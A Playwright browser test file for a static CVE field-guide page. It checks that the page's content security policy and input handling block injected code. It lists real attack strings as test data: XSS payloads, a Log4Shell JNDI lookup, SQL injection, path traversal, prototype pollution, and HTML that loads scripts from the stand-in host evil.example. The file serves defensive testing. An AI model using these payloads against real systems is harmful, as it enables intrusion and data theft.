// Attacks the finished page in a real browser and checks that nothing gets through.
//
//   npm install --no-save playwright && npx playwright install chromium   (once)
//   cd website && node --test
//
// The page is served from a made-up address. Any request it sends anywhere else is caught
// and counts as a failure. Nothing here reaches the internet.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { after, before, describe, test } from 'node:test';
import { OUTPUT } from '../build.mjs';
import { safeLink } from '../src/guard.js';

const HOME = 'https://guide.example/';
const html = readFileSync(OUTPUT, 'utf8');

let chromium;
try {
  ({ chromium } = createRequire(import.meta.url)('playwright'));
} catch {
  // Reported below as a skipped test, with the reason.
}

// Every payload sets window.breached if it ever runs, or asks for a file from evil.example.
const PAYLOADS = [
  '<script>window.breached=1</script>',
  '<img src=x onerror=window.breached=1>',
  '<img src=https://evil.example/pixel>',
  '<svg onload=window.breached=1>',
  '<svg><script>window.breached=1</script></svg>',
  '<svg><animate onbegin=window.breached=1 attributeName=x dur=1s>',
  '<details open ontoggle=window.breached=1><summary>x</summary></details>',
  '<iframe srcdoc="<script>parent.breached=1</script>"></iframe>',
  '<iframe src="javascript:parent.breached=1"></iframe>',
  '<a href="javascript:window.breached=1" id=x>click</a>',
  '<input autofocus onfocus=window.breached=1>',
  '<video><source onerror=window.breached=1></video>',
  '<math><mtext></form><form><mglyph><style></math><img src onerror=window.breached=1>',
  '<option><style></option></select><img src=x onerror=window.breached=1></style>', // CVE-2020-11023
  '<noscript><p title="</noscript><img src=x onerror=window.breached=1>">',
  '"><img src=x onerror=window.breached=1>',
  "' onmouseover='window.breached=1",
  '</textarea><script>window.breached=1</script>',
  '</script><script>window.breached=1</script>',
  '--><script>window.breached=1</script><!--',
  '<base href="https://evil.example/">',
  '<link rel=stylesheet href=https://evil.example/x.css>',
  '<meta http-equiv=refresh content="0;url=https://evil.example/">',
  '<form action=https://evil.example/><button>x</button></form>',
  'javascript:window.breached=1',
  '${window.breached=1}',
  '{{constructor.constructor("window.breached=1")()}}',
  '${jndi:ldap://evil.example/a}', // CVE-2021-44228
  "'; DROP TABLE flaws; --", // CVE-2023-34362
  '../../../../etc/passwd', // CVE-2021-41773
  '__proto__',
  'constructor',
  '{"__proto__":{"breached":1},"constructor":{"prototype":{"breached":1}}}',
  '{"cve":"<img src=x onerror=window.breached=1>","done":["<b>"],"query":{"toString":"x"},"sort":"constructor"}',
  '\u202e\u2066gnp.exe\u2069',
];

// The page as it would be with no content policy at all, to prove that the attacks are real.
const defenseless = html.replace(/(Content-Security-Policy" content=")[^"]+/, "$1default-src * data: 'unsafe-inline' 'unsafe-eval'");

const MARKUP = 'script, img, iframe, object, embed, base, form, link, video, math, a[href^="javascript" i], meta[http-equiv="refresh" i]';

describe('the page under attack', { skip: chromium ? false : 'Playwright is not installed. See the top of this file.', concurrency: 6 }, () => {
  let browser;
  before(async () => { browser = await chromium.launch(); });
  after(() => browser?.close());

  // Opens the page and records everything it should never do.
  async function open({ body = html, hash = '', before: prepare, ...options } = {}) {
    const context = await browser.newContext({ viewport: { width: 1200, height: 800 }, reducedMotion: 'reduce', ...options });
    const page = await context.newPage();
    page.setDefaultTimeout(5000);
    const bad = [];
    page.on('pageerror', (error) => bad.push(`error: ${error.message}`));
    page.on('dialog', (dialog) => { bad.push(`dialog: ${dialog.message()}`); dialog.dismiss(); });
    page.on('popup', () => bad.push('popup'));
    await context.route('**/*', (route) => {
      const url = route.request().url();
      if (url.split('#')[0] === HOME) return route.fulfill({ contentType: 'text/html; charset=utf-8', body });
      bad.push(`request: ${url}`);
      return route.abort();
    });
    if (prepare) await page.addInitScript(prepare.run, prepare.input);
    await page.goto(HOME + hash);
    return { page, bad, close: () => context.close() };
  }

  const finished = (page) => page.waitForFunction(() => document.getElementById('stopped').textContent !== 'Testing');
  const input = (page, id, text) =>
    page.evaluate(([name, value]) => {
      const box = document.getElementById(name);
      box.value = value;
      box.dispatchEvent(new Event('input', { bubbles: true }));
    }, [id, text]);

  // What the page looks like to an attacker who hopes something slipped in.
  const inspect = (page) =>
    page.evaluate((markup) => ({
      breached: window.breached ?? {}.breached ?? null,
      markup: document.querySelectorAll(markup).length,
      handlers: [...document.querySelectorAll('*')].filter((node) => node.getAttributeNames().some((name) => name.startsWith('on'))).length,
      links: [...document.querySelectorAll('a')].map((link) => link.getAttribute('href')),
    }), MARKUP);

  async function assertClean(page, bad, label) {
    const seen = await inspect(page);
    assert.equal(seen.breached, null, `${label}: code ran`);
    assert.equal(seen.markup, 1, `${label}: the page's own script is the only such element`);
    assert.equal(seen.handlers, 0, `${label}: no inline handlers`);
    for (const href of seen.links) assert.ok(href.startsWith('#') || safeLink(href) === href, `${label}: ${href}`);
    assert.deepEqual(bad, [], label);
  }

  test('loads alone, throws nothing and stops all ten attacks', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.equal(await page.locator('.verdict', { hasText: /^Stopped\./ }).count(), 10);
    await page.click('#again');
    await page.waitForFunction(() => !document.getElementById('again').disabled);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    await assertClean(page, bad, 'after the ten attacks');
    await close();
  });

  test('the page admits it when an attack works', async () => {
    const { page, bad, close } = await open({ body: defenseless });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '6 of 10 stopped');
    const failed = await page.evaluate(() => [...document.querySelectorAll('#attacks > li')].filter((row) => row.querySelector('.verdict').textContent.startsWith('Not confirmed')).map((row) => row.id));
    assert.deepEqual(failed, ['attack-raw-html', 'attack-run-text', 'attack-outside-script', 'attack-exfiltrate']);
    assert.ok(bad.some((line) => line.startsWith('request: https://image.example')), 'without the policy, the request really leaves');
    await close();
  });

  test('a browser without Trusted Types is still protected by the rest of the policy', async () => {
    const body = html.replace("; require-trusted-types-for 'script'; trusted-types 'none'", '');
    assert.notEqual(body, html);
    // The page explains a policy line that is now missing, so take the text from the full one.
    const { page, bad, close } = await open({ body });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.match(await page.textContent('#attack-raw-html .verdict'), /kept its script from running/);
    assert.equal((await inspect(page)).breached, null);
    assert.deepEqual(bad, []);
    await close();
  });

  test('every payload typed into every box stays text', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    for (const payload of PAYLOADS) {
      for (const box of ['query', 'vector', 'draft']) await input(page, box, payload);
      await assertClean(page, bad, payload);
      const shown = await page.evaluate(() => [...document.querySelector('.echo').childNodes].filter((node) => node.nodeType === 3).map((node) => node.data).join(''));
      assert.equal(shown, payload.replace(/[\u202e\u2066\u2069]/g, ''), 'shown exactly as typed');
    }
    await close();
  });

  test('payloads in the address bar do nothing', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    const openRows = () => page.evaluate(() => [...document.querySelectorAll('.flaw[open]')].map((row) => row.id));
    const atStart = await openRows();
    for (const payload of PAYLOADS) {
      await page.evaluate((text) => { location.hash = text; }, payload);
      await assertClean(page, bad, payload);
    }
    assert.deepEqual(await openRows(), atStart);
    await page.evaluate(() => { location.hash = 'cve-2014-0160'; });
    await page.waitForFunction(() => document.getElementById('cve-2014-0160').open);
    await close();
  });

  test('payloads in saved data are dropped (CVE-2019-10744)', async () => {
    const saved = [
      ...PAYLOADS,
      'null', '5', '"text"', '[]', '{"done":"do-update"}', '{"done":[null,5,{},["do-update"]]}',
      `{"done":${JSON.stringify(Array(200000).fill('do-update'))}}`,
    ];
    const { page, bad, close } = await open();
    for (const text of saved) {
      await page.evaluate((value) => localStorage.setItem('cve-field-guide', value), text);
      await page.reload();
      await finished(page);
      await assertClean(page, bad, text.slice(0, 80));
      assert.equal(await page.locator('#query').inputValue(), '', 'only the checklist is read back');
    }
    await page.evaluate(() => localStorage.setItem('cve-field-guide', '{"done":["do-update","constructor","<b>"],"query":"x"}'));
    await page.reload();
    assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll('#protect :checked')].map((box) => box.id)), ['do-update']);
    await close();
  });

  test('payloads handed over by a previous version of the page are checked too', async () => {
    const run = (saved) => {
      window.claude = { hot: { snapshot: (get) => { window.takeSnapshot = get; }, ready: (use) => use(JSON.parse(saved)) } };
    };
    const hostile = JSON.stringify({
      cve: 'constructor', vector: 'CVSS:3.1/AV:X', query: '<img src=x onerror=window.breached=1>', show: '__proto__', sort: 'toString',
      draft: { toString: 'x' }, done: ['do-long', '<script>'], extra: 1,
    });
    const { page, bad, close } = await open({ before: { run, input: hostile } });
    await finished(page);
    await assertClean(page, bad, 'hostile state');
    const kept = await page.evaluate(() => window.takeSnapshot());
    assert.equal(kept.cve, 'CVE-2021-44228');
    assert.equal(kept.show, 'all');
    assert.equal(kept.sort, 'new');
    assert.deepEqual(kept.done, ['do-long']);
    assert.equal('extra' in kept, false);
    await close();

    const good = JSON.stringify({ ...kept, cve: 'CVE-2014-0160', vector: 'CVSS:3.1/AV:P/AC:H/PR:H/UI:R/S:U/C:L/I:N/A:N', query: 'memory', sort: 'score' });
    const second = await open({ before: { run, input: good } });
    assert.equal(await second.page.locator('#pick').inputValue(), 'CVE-2014-0160');
    assert.equal(await second.page.textContent('#score'), '1.6');
    assert.equal(await second.page.locator('#query').inputValue(), 'memory');
    await second.close();
  });

  test('HTML slipped into the page before it reaches you cannot run or load anything', async () => {
    // Meta refresh is left out on purpose: no content policy can stop it. The page says so.
    const injected = PAYLOADS.filter((payload) => payload.startsWith('<') && !payload.includes('refresh')).join('\n');
    const loads = '<script src="https://evil.example/x.js"></script><script type=module>window.breached=1</script><object data="https://evil.example/x"></object><embed src="https://evil.example/x"><style>@import "https://evil.example/x.css"; body { background: url(https://evil.example/x) }</style><p style="background:url(https://evil.example/x)">x</p>';
    const inject = (body, spot) => body.replace(spot, () => `${loads}${injected}</math></svg></noscript></select></style>${spot}`);

    const control = await open({ body: inject(defenseless, '<main>') });
    await control.page.waitForFunction(() => window.breached);
    assert.ok(control.bad.some((line) => line.includes('evil.example')), 'without the policy, the same HTML runs and loads files');
    await control.close();

    for (const spot of ['<main>', '</main>']) {
      const { page, bad, close } = await open({ body: inject(html, spot) });
      await page.waitForTimeout(300);
      assert.equal(await page.evaluate(() => window.breached ?? null), null);
      assert.equal(await page.evaluate(() => document.baseURI), HOME, 'an injected base tag is ignored');
      assert.deepEqual(bad.filter((line) => line.startsWith('request') || line.startsWith('dialog')), []);
      await close();
    }
  });

  test('a script or style with one changed character does not run', async () => {
    const script = await open({ body: html.replace("'use strict';", "'use strict' ;") });
    await script.page.waitForTimeout(300);
    assert.equal(await script.page.textContent('#stopped'), 'Testing');
    assert.equal(await script.page.locator('#flaws *').count(), 0);
    await script.close();
    const style = await open({ body: html.replace('--hot: #ff4f00', '--hot: #ff4f01') });
    assert.equal(await style.page.evaluate(() => getComputedStyle(document.body).marginTop), '8px', 'browser default, so no styles applied');
    await style.close();
  });

  test('five million characters in each box do not freeze the page (CVE-2022-25883)', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    const slowest = await page.evaluate(() => {
      const huge = '<'.repeat(5_000_000);
      return Math.max(...['query', 'vector', 'draft'].map((id) => {
        const box = document.getElementById(id);
        box.value = huge;
        const start = performance.now();
        box.dispatchEvent(new Event('input', { bubbles: true }));
        return performance.now() - start;
      }));
    });
    assert.ok(slowest < 500, `${Math.round(slowest)} ms`);
    assert.equal(await page.locator('#query').inputValue().then((text) => text.length), 80);
    assert.equal(await page.locator('#draft').inputValue().then((text) => text.length), 400);
    assert.deepEqual(bad, []);
    await close();
  });

  test('the scale, the search and the checklist work', async () => {
    const { page, bad, close } = await open();
    await page.selectOption('#pick', 'CVE-2014-0160');
    assert.equal(await page.textContent('#score'), '7.5');
    await page.click('#higher');
    assert.notEqual(await page.textContent('#flawId'), 'CVE-2014-0160');
    await page.selectOption('#pick', 'CVE-2021-44228');
    await page.check('input[name=C][value=N]');
    await page.check('input[name=I][value=N]');
    await page.check('input[name=A][value=N]');
    assert.equal(await page.textContent('#score'), '0.0');
    assert.match(await page.textContent('#flawText'), /real flaw scores 10\.0/);
    await page.click('#reset');
    assert.equal(await page.textContent('#score'), '10.0');
    await page.fill('#vector', 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N');
    assert.equal(await page.textContent('#score'), '6.1');
    await page.fill('#vector', 'nonsense');
    assert.match(await page.textContent('#vectorNote'), /Not a complete/);

    await page.fill('#query', 'ransomware nobody would write this');
    assert.ok(await page.locator('#none').isVisible());
    await page.click('#clear');
    await page.selectOption('#show', 'ransomware');
    assert.equal(await page.textContent('#found'), `${await page.locator('.flaw').count()} flaws`);
    await page.selectOption('#sort', 'score');
    assert.equal(await page.locator('.flaw .points').first().textContent(), '10.0');
    await page.goto(`${HOME}#cve-2024-3094`);
    await page.waitForFunction(() => document.getElementById('cve-2024-3094')?.open);

    await page.check('#do-backup');
    assert.match(await page.textContent('#progress'), /^1 of 23 done/);
    await page.reload();
    assert.ok(await page.isChecked('#do-backup'));
    assert.deepEqual(bad, []);
    await close();
  });

  test('fits a phone, a tablet and a desktop in both themes', async () => {
    for (const colorScheme of ['light', 'dark']) {
      for (const width of [320, 360, 720, 1200, 1600]) {
        const { page, close } = await open({ viewport: { width, height: 800 }, colorScheme });
        await page.evaluate(() => document.querySelectorAll('details').forEach((row) => { row.open = true; }));
        const over = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
        assert.ok(over <= 0, `${over}px too wide at ${width}px, ${colorScheme}`);
        await close();
      }
    }
  });

  test('every control has a name, and the advice works without JavaScript', async () => {
    const { page, close } = await open();
    await finished(page);
    const nameless = await page.evaluate(() =>
      [...document.querySelectorAll('button, input, select, textarea, a')]
        .filter((node) => !(node.labels?.[0] ?? node).textContent.trim() && !node.getAttribute('aria-label'))
        .map((node) => node.outerHTML.slice(0, 100)));
    assert.deepEqual(nameless, []);
    const missing = await page.evaluate(() => [...document.querySelectorAll('a[href^="#"]')].map((a) => a.getAttribute('href').slice(1)).filter((id) => !document.getElementById(id)));
    assert.deepEqual(missing, [], 'every link on the page has a target');
    await close();
    const plain = await open({ javaScriptEnabled: false });
    assert.ok(await plain.page.locator('#hacked li').first().isVisible());
    assert.ok(await plain.page.locator('noscript p').isVisible());
    await plain.close();
  });
});
